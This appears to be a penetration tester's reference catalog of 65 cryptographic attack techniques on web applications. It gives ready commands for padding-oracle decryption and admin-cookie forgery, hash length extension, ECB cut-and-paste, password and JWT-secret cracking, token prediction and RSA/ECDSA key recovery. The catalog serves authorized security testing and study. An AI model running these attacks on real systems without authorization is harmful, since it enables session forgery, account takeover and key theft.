# Applied-Crypto Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload/command and when to use it. Grouped §A–§H. Foundation: Vaudenay, Joux, Håstad,
Bleichenbacher, Argyros–Kiayias + HackTricks, CryptoHack/cryptopals, PayloadsAllTheThings,
and real CVEs. Replace any destructive action with a read-only PoC and forge only your own
test tokens in client work. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

> **Count check:** §A 8 · §B 7 · §C 8 · §D 8 · §E 10 · §F 8 · §G 10 · §H 6 = **65**
> distinct techniques. Pick by fingerprint (`01` §6) and surface (`01` §1).

---

## §A — Fingerprinting & detection primitives

**▸ A1. Peel the encoding ★.** Before any crypto theory, decode every layer; "encrypted"
is often just base64/hex of readable data.
```bash
echo '‹blob›' | base64 -d | xxd | head      # base64url: tr '_-' '/+' first; try twice (double-encoded)
```

**▸ A2. Block-size measurement.** Decoded length a multiple of 16 (or 8) → block cipher;
grow input until a whole new block appears to confirm size & your offset.
```
len(cipher) % 16 == 0 → AES block mode;  +1 input byte causes a 16-byte jump at boundary
```

**▸ A3. ECB identical-block probe ★.** Submit ≥2 blocks of identical bytes; repeated
ciphertext blocks = ECB.
```
field = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"  (32×A) → two equal 16-byte cipher blocks ⇒ ECB
```

**▸ A4. Malleability / integrity probe ★.** Flip one byte of the decoded ciphertext and
resubmit. Accepted/different-error ⇒ no MAC (bit-flip & oracle candidate).
```bash
# flip last byte, re-encode, resend; compare response to baseline
```

**▸ A5. Padding-oracle signal split.** Corrupt only the final block; a distinct
"padding/decryption" response vs a later app error = padding oracle (`02`).
```
status 500 "padding invalid"   vs   status 200 "user not found"  ⇒ oracle
```

**▸ A6. Timing oracle probe.** No visible difference, but valid-vs-invalid padding/MAC
differ in time → sample N requests, compare medians (stealth oracle, and `==` comparisons).
```bash
for i in $(seq 1 200); do curl -s -w '%{time_total}\n' -o /dev/null ‹url with guess›; done | sort -n
```

**▸ A7. Appended-MAC/hash detection.** A fixed-size tail (16/20/32/48/64 B, or 32/40/64
hex) that changes with content but not with length = a hash/MAC appended (`05`).
```
value = base64(data) "." hex(32B)   ⇒ data + HMAC-SHA256
```

**▸ A8. Token-corpus entropy & structure ★.** Harvest many tokens; shared prefix/suffix,
monotonicity, fixed charset, or time-correlation → predictable (`06`).
```bash
for i in $(seq 1 30); do ‹request token›; done | sort | uniq -c   # eyeball structure/entropy
```

---

## §B — ECB mode attacks

**▸ B1. ECB structure leakage.** Identical plaintext blocks reveal repetition/patterns
(the "ECB penguin"); map which parts of a record repeat.
```
cookie blocks repeat where plaintext repeats → infer field layout
```

**▸ B2. ECB byte-at-a-time decryption ★.** When your input is prepended to an unknown
secret and ECB-encrypted (`E(attacker‖SECRET)`), recover the secret one byte per block.
```
send "AAAAAAAAAAAAAAA" (15) → last secret byte sits in a known block;
brute the 16th byte with "AAAAAAAAAAAAAAAX" for all X, match ciphertext block; shift & repeat
```
⚑ Works for suffix secrets; for `E(SECRET‖attacker)` reverse the alignment.

**▸ B3. ECB cut-and-paste ★.** Rearrange whole ciphertext blocks to assemble a forged
record (classic `role=admin` cookie forge).
```
craft input so "admin"+PKCS7pad fills one block → splice that block over the "user" block
email=AAAAAAAAAAadmin\x0b…\x0b  → copy the 'admin' block into the role position
```

**▸ B4. ECB block-aligned field injection.** Pad your input to a block boundary so an
appended field (role/flag) starts in a block you fully control, then overwrite it.
```
pad username to 16·k so "&role=" begins a fresh block → replace that block
```

**▸ B5. ECB dictionary / known-plaintext match.** Encrypt candidate blocks via a chosen-
plaintext surface, build a codebook, and decrypt the target by lookup.
```
if you can encrypt arbitrary blocks, map E(block)→block for small/structured plaintexts
```

**▸ B6. ECB duplicate-block authz leak.** Equal ciphertext blocks across *different users'*
tokens reveal shared plaintext (same role/tenant) — an oracle for guessing structure.
```
two users' cookies share block 3 ⇒ same role/tenant in that block
```

**▸ B7. ECB + no integrity splice to privesc.** Combine B3/B4 with a surface that reflects
your ciphertext back as auth → forged admin session with no key.
```
assemble {user:admin} from blocks you generated via the signup/email field
```

---

## §C — CBC & padding-oracle attacks

**▸ C1. CBC padding-oracle decryption ★.** One oracle bit/query recovers plaintext byte by
byte, whole message, no key (`02` §3).
```bash
padbuster https://t/p "‹CT›" 16 -cookies "auth=‹CT›" -encoding 0
```

**▸ C2. CBC-R forgery (encrypt chosen plaintext) ★.** Same oracle encrypts arbitrary
plaintext into a valid ciphertext → forge cookies/tokens (`02` §4).
```bash
padbuster https://t/p "‹CT›" 16 -cookies "auth=‹CT›" -encoding 0 -plaintext '{"role":"admin"}'
```

**▸ C3. CBC bit-flipping tamper ★.** Unauthenticated CBC + known plaintext: flip
`C_{i-1}[j] ^= old^new` to change `P_i[j]` (garbles the prior block).
```
role=user → role=admin : set C_{prev}[j] = C_{prev}[j] ^ ord('u') ^ ord('a') …
```

**▸ C4. IV bit-flip (first block) ★.** IV sent with ciphertext → flip IV bytes to tamper
block 1 with **no** collateral garble.
```
IV[j] := IV[j] ^ old ^ new      # cleanest CBC tamper
```

**▸ C5. IV = key recovery.** Scheme sets IV = key (Rails-era MessageEncryptor, tutorials);
recover/derive IV ⇒ recover the key.
```
if construction leaks IV and IV==key → decrypt everything; flag even without full recovery
```

**▸ C6. Static/predictable IV exploitation.** Constant IV across messages → chosen-
plaintext leakage and some forgeries; predictable IV enables BEAST-style decryption.
```
same first block ↔ same first plaintext block across messages
```

**▸ C7. Timing padding oracle.** No error diff but timing differs (padding checked before
MAC) → statistical oracle; drive a custom script on the timing bit.
```
median(valid-pad) ≠ median(invalid-pad)  → feed bit into the C1/C2 routine
```

**▸ C8. Partial/last-block padding-oracle tamper.** Even without full decrypt, flip only
the final block to extend/alter a known trailing field (e.g. expiry) via pad manipulation.
```
adjust last block to re-pad a shortened/extended payload the app still accepts
```

---

## §D — Stream / CTR / GCM & nonce attacks

**▸ D1. Stream/CTR bit-flipping ★.** `C=P⊕KS`: flipping ciphertext bit flips that exact
plaintext bit, no garble, no block alignment — tamper any known byte.
```
C[i] := C[i] ^ old ^ new        # change admin=0 → admin=1 directly
```

**▸ D2. Keystream reuse (two-time pad) ★.** Same key+nonce on two messages →
`C1⊕C2 = P1⊕P2`; crack with crib-dragging / known plaintext.
```python
x = bytes(a^b for a,b in zip(c1,c2))   # XOR of plaintexts; drag known words
```

**▸ D3. Keystream recovery from one known plaintext ★.** Know `P1` under a reused
nonce/keystream → `KS = C1⊕P1`, then decrypt/forge any other message on that keystream.
```python
ks = bytes(c^p for c,p in zip(c1,p1)); p2 = bytes(c^k for c,k in zip(c2,ks))
```

**▸ D4. GCM nonce reuse → auth-key recovery (forbidden attack) ★.** Two messages under one
(key,nonce) → solve a polynomial over GF(2^128) for the subkey `H` → **forge tags** for
new ciphertexts without the key.
```
collect (C,tag) pairs sharing a nonce → recover H (nonce-disrespecting-adversaries) → forge
```
[Böck et al., Nonce-Disrespecting Adversaries (2016)](https://www.blackhat.com/docs/us-16/materials/us-16-Devlin-Nonce-Disrespecting-Adversaries-Practical-Forgery-Attacks-On-GCM-In-TLS.pdf).

**▸ D5. GCM/CTR plaintext XOR tamper under known content.** GCM confidentiality is CTR —
if you can also forge/bypass the tag (D4, or tag not checked), flip plaintext bits freely.
```
flip ciphertext bits of a known field; supply a forged/empty tag if unverified
```

**▸ D6. Truncated-tag / weak-MAC forgery.** Short GCM/MAC tags (e.g. 32-bit) make blind
forgery feasible; many systems accept truncated tags.
```
repeatedly submit random tags on a chosen ciphertext until a short tag is accepted
```

**▸ D7. Nonce-as-counter predictability.** Deterministic/sequential nonces you can predict
enable chosen-nonce attacks and collision forcing (drive toward D2/D4).
```
nonce = request_count or timestamp → force a collision with an earlier message
```

**▸ D8. Fixed-nonce stream cipher (RC4/ChaCha20/CTR) across users.** Same keystream per
user/session → cross-decrypt or forge other users' encrypted fields.
```
two users encrypted under same (key,nonce) → D2/D3 across their cookies
```

---

## §E — Hash & MAC attacks

**▸ E1. Hash length extension ★.** MAC built as `H(secret‖msg)` with Merkle–Damgård
(MD5/SHA1/SHA256/SHA512) → append data + forge a valid MAC without the secret.
```bash
hash_extender -d 'user=bob' -s ‹known-hash› -a '&admin=1' -f sha256 -l ‹secret-len-guess›
```
[SANS: Hash Length Extension Attacks](https://isc.sans.edu/diary/22792);
[Length extension attack (Wikipedia)](https://en.wikipedia.org/wiki/Length_extension_attack).

**▸ E2. Length-extension secret-length brute ★.** Unknown secret length → loop the guess
(e.g. 8–40) and submit each forged MAC until one is accepted.
```bash
for L in $(seq 8 40); do hash_extender -d DATA -s SIG -a APP -f sha1 -l $L --out-data-format=html; done
```

**▸ E3. HMAC vs naive hash recognition.** If forging via E1 works → it's `hash(secret‖msg)`,
not HMAC; if it never works, the construction is HMAC/SHA-3 (attack the key instead).
```
HMAC resists length extension; SHA-3/Keccak resists it; MD5/SHA1/SHA2 naive-prefix do not
```

**▸ E4. Signature stripping / MAC-not-verified ★.** Remove or blank the signature/MAC (or
set it empty) — many apps skip verification when absent/malformed.
```
value=data.            (empty sig)        value=data            (no sig field) → still accepted?
```

**▸ E5. Timing side channel on MAC/token compare ★.** Byte-by-byte `==` comparison leaks
the correct prefix via timing → recover a valid MAC/token one byte at a time.
```
measure response time per guessed byte; the correct byte runs marginally longer
```

**▸ E6. MAC truncation / collision abuse.** App compares only first N bytes/hex of the MAC
→ 2^N blind forgery; or weak-hash collisions let two messages share a MAC.
```
server checks sig[:8] → brute an 8-hex-char match (feasible); or MD5-collide two payloads
```

**▸ E7. MD5/SHA-1 collision abuse ★.** Chosen-prefix collisions let two distinct files/
docs share a hash — forge a "signed-by-hash" artifact, bypass hash allowlists.
```
hashclash / Marc Stevens chosen-prefix; e.g. Flame-style, two installers one MD5
```

**▸ E8. bcrypt 72-byte truncation ★.** bcrypt ignores input past 72 bytes → long passwords
collide; with a long shared prefix, auth bypass / password confusion (cf. Okta 2024).
```
"A"*72 == "A"*72+"anything"  under bcrypt → login with a truncated/overlong variant
```

**▸ E9. Fast-hash / unsalted password cracking ★.** MD5/SHA1/SHA256 (unsalted or global
salt) password hashes crack at GPU speed; rainbow tables for unsalted.
```bash
hashcat -m 0 hashes.txt rockyou.txt        # -m 100 SHA1, -m 1400 SHA256, -m 3200 bcrypt (slow)
```

**▸ E10. Missing-pepper / predictable-salt leverage.** Salt stored next to hash or derived
from username → precompute per-user; no pepper → DB leak alone cracks offline.
```
salt=username → wordlist×known-salt attack; flag absent server-side pepper/KDF
```

---

## §F — Randomness & token prediction

**▸ F1. Non-CSPRNG in security context ★.** `Math.random()`, PHP `rand()/mt_rand()`,
`java.util.Random`, Python `random` used for tokens → predictable, not CSPRNG.
```
token source is Math.random/mt_rand/Random (not crypto.randomBytes/secrets/SecureRandom) ⇒ attackable
```
[Android/OWASP: weak PRNG](https://developer.android.com/privacy-and-security/risks/weak-prng).

**▸ F2. Mersenne Twister state recovery (PHP mt_rand / Python random) ★.** Collect 624
consecutive 32-bit outputs → untemper → recover full state → predict all future tokens.
```python
# randcrack (Python): rc.submit(known_output)*624 → rc.predict_getrandbits(32)
```

**▸ F3. `java.util.Random` 48-bit seed solve ★.** LCG with 48-bit seed; two consecutive
`nextInt()`/`nextLong()` outputs → brute/solve the seed → predict the stream.
```
seed recoverable from a couple of outputs; then token_{n+1} is deterministic
```

**▸ F4. Time-seeded token prediction ★.** PRNG seeded with `time()`/`microtime()`/PID →
brute the small seed space around the observed request timestamp.
```python
for t in range(now-5, now+1): random.seed(t); if gen()==observed: print("seed",t)
```
[Argyros–Kiayias, "I Forgot Your Password" (USENIX 2012)](https://www.usenix.org/conference/usenixsecurity12/i-forgot-your-password-randomness-attacks-against-php-applications).

**▸ F5. Predictable password-reset token → ATO ★.** Token = `md5(email+time)` / counter /
weak PRNG → compute the victim's token, reset their password (chain with `../auth`).
```
know scheme + timestamp → forge victim's reset link directly
```

**▸ F6. Sequential / low-entropy session or API tokens.** IDs that increment, or short
tokens, → enumerate or brute neighbors (also IDOR territory).
```
session=1001,1002… or 6-char token → enumerate; measure real entropy, not length
```

**▸ F7. UUIDv1 prediction ★.** Version-1 UUID encodes timestamp + MAC + clock seq → given
one, narrow and guess others (reset/invite tokens that use UUIDv1).
```
uuid …-1xxx-… (version nibble 1) → reconstruct time+node; tools: sandwich/uuid-fuzz
```

**▸ F8. CSRF/OAuth-state/nonce predictability.** Anti-CSRF or OAuth `state` from a weak/
fixed source → forge it to defeat CSRF or do OAuth code injection (see `../oauth-saml`).
```
state is constant or PRNG-derived → attacker precomputes it → CSRF/login-CSRF
```

---

## §G — RSA & asymmetric attacks

**▸ G1. Textbook (no-padding) RSA malleability ★.** No OAEP/PKCS padding →
`(m·s)^e = c·s^e mod n`; blind the server into decrypting/signing a related value.
```
submit c' = c·2^e mod n → server returns 2·m → divide by 2 offline
```

**▸ G2. Low public exponent e=3, no padding ★.** If `m^3 < n` (small/short message) the
cube root over the integers *is* the plaintext — no modulus involved.
```python
from gmpy2 import iroot; m,exact = iroot(c,3)   # m = c**(1/3) if m^e<n
```

**▸ G3. Håstad broadcast (same m to e recipients) ★.** Same message under e=3 to ≥3
different moduli → CRT the ciphertexts → integer cube root → plaintext.
```
c_i under n_i (i=1..3), e=3 → CRT → M=m^3 → iroot(M,3)=m
```

**▸ G4. Common-modulus attack ★.** Same `n`, two coprime exponents `e1,e2` on the same `m`
→ Bézout `a·e1+b·e2=1` → `m = c1^a · c2^b mod n`, no factoring.
```python
g,a,b = egcd(e1,e2); m = pow(c1,a,n)*pow(c2,b,n) % n
```

**▸ G5. Franklin–Reiter related-message (low e).** Two messages with a known linear
relation under the same key → GCD of polynomials recovers both.
```
m2 = m1 + r (r known), e=3 → compute gcd(x^e−c1,(x+r)^e−c2) over Z_n → root = m1
```

**▸ G6. Wiener / small-d attack.** Small private exponent `d < n^0.25` → continued-fraction
expansion of `e/n` recovers `d` directly.
```bash
RsaCtfTool --publickey key.pem --attack wiener --uncipher c   # also boneh-durfee for larger d
```

**▸ G7. Weak-modulus factoring ★.** Short/badly-generated `n`, close primes (Fermat), or
shared factors across keys (batch-GCD) → factor `n` → full private key.
```bash
RsaCtfTool --publickey key.pem --attack factordb,fermat,ecm,pollard_p_1 --private
```

**▸ G8. Bleichenbacher PKCS#1 v1.5 padding oracle (overview) ★.** A server that reveals
valid-vs-invalid PKCS#1v1.5 RSA padding (TLS RSA kex, JWE RSA1_5, decryption APIs) →
adaptive queries decrypt/sign (ROBOT). Deep; detect then use a dedicated tool.
```
oracle on RSA-PKCS1v1.5 decryption → "Million Message Attack"; ROBOT scanner to detect
```

**▸ G9. RSA signature-verification bypass ★.** Bleichenbacher '06 (e=3, improper PKCS#1
parse → forge sigs without key), or an app that compares a *recomputed hash* loosely /
accepts any `s` → forge signatures.
```
e=3 + lazy ASN.1 parse → craft a perfect cube that looks like valid padding+hash
```

**▸ G10. ECDSA nonce reuse / bias ★.** Two signatures reusing nonce `k` (same `r`) → solve
`k` then the **private key** `d`; biased/partial-`k` → lattice (LLL) recovery.
```
k=(z1−z2)/(s1−s2) mod n ; d=(s1·k−z1)/r mod n   (PS3/Sony-style); partial k → lattice
```

---

## §H — Encoding, applied & misc

**▸ H1. Encoding-as-encryption bypass ★.** "Encrypted" value is just base64/hex/XOR →
decode, tamper the plaintext, re-encode; no crypto at all.
```bash
echo '‹b64›' | base64 -d           # edit JSON, re-base64, resubmit
```

**▸ H2. Single-byte / repeating-key XOR "encryption".** Homegrown XOR obfuscation →
frequency analysis or known-plaintext recovers the key instantly.
```python
key = c[0] ^ ord('{')      # if plaintext is JSON starting '{' ; then decrypt all
```

**▸ H3. Oracle via compression (CRIME/BREACH-style).** Secret reflected in a compressed-
then-encrypted response → guess the secret char-by-char from length changes.
```
inject guesses alongside a secret; shorter compressed length = correct guess prefix
```

**▸ H4. Key/secret reuse across contexts ★.** Same key for cookies and CSRF, or same HMAC
secret across environments (dev key in prod, leaked in JS/git) → forge everything.
```bash
grep -rEi 'secret|hmac|aes|APP_KEY|JWT_SECRET' ‹js bundles, .git, .env, mobile apk›
```

**▸ H5. Weak/guessable symmetric key ★.** Short, dictionary, or default key → offline brute
of the HMAC/AES key against a known (data, MAC) or (plaintext, ciphertext) pair.
```bash
hashcat -m 1450 jwt.txt wordlist.txt      # HMAC-SHA256 (JWT) secret brute; same idea for cookie HMACs
```

**▸ H6. Hardcoded/leaked key exploitation.** Key found in client JS, mobile app, repo, or
docs → decrypt/forge directly (the fastest "crypto attack" of all).
```
APP_KEY=base64:… in a committed .env  → sign/decrypt as the server
```

---

## Choosing fast

- Opaque blob the server trusts → **§A** fingerprint first (decode, measure, probe).
- Decodes to readable data → **§H1** (it's encoding; tamper).
- ECB confirmed → **§B** (byte-at-a-time / cut-and-paste).
- Unauthenticated CBC → **§C** (oracle decrypt+forge, or bit-flip/IV).
- Stream/CTR/GCM → **§D** (keystream reuse, GCM nonce reuse).
- Appended hash/MAC → **§E** (length extension, stripping, timing, truncation).
- Password hashes → **§E8–E10** (bcrypt-72, cracking).
- Random-looking token → **§F** (PRNG/time-seed/UUIDv1 prediction).
- RSA/ECDSA in play → **§G**.
- Shared/leaked/weak key → **§H4–H6** (fastest when it applies).
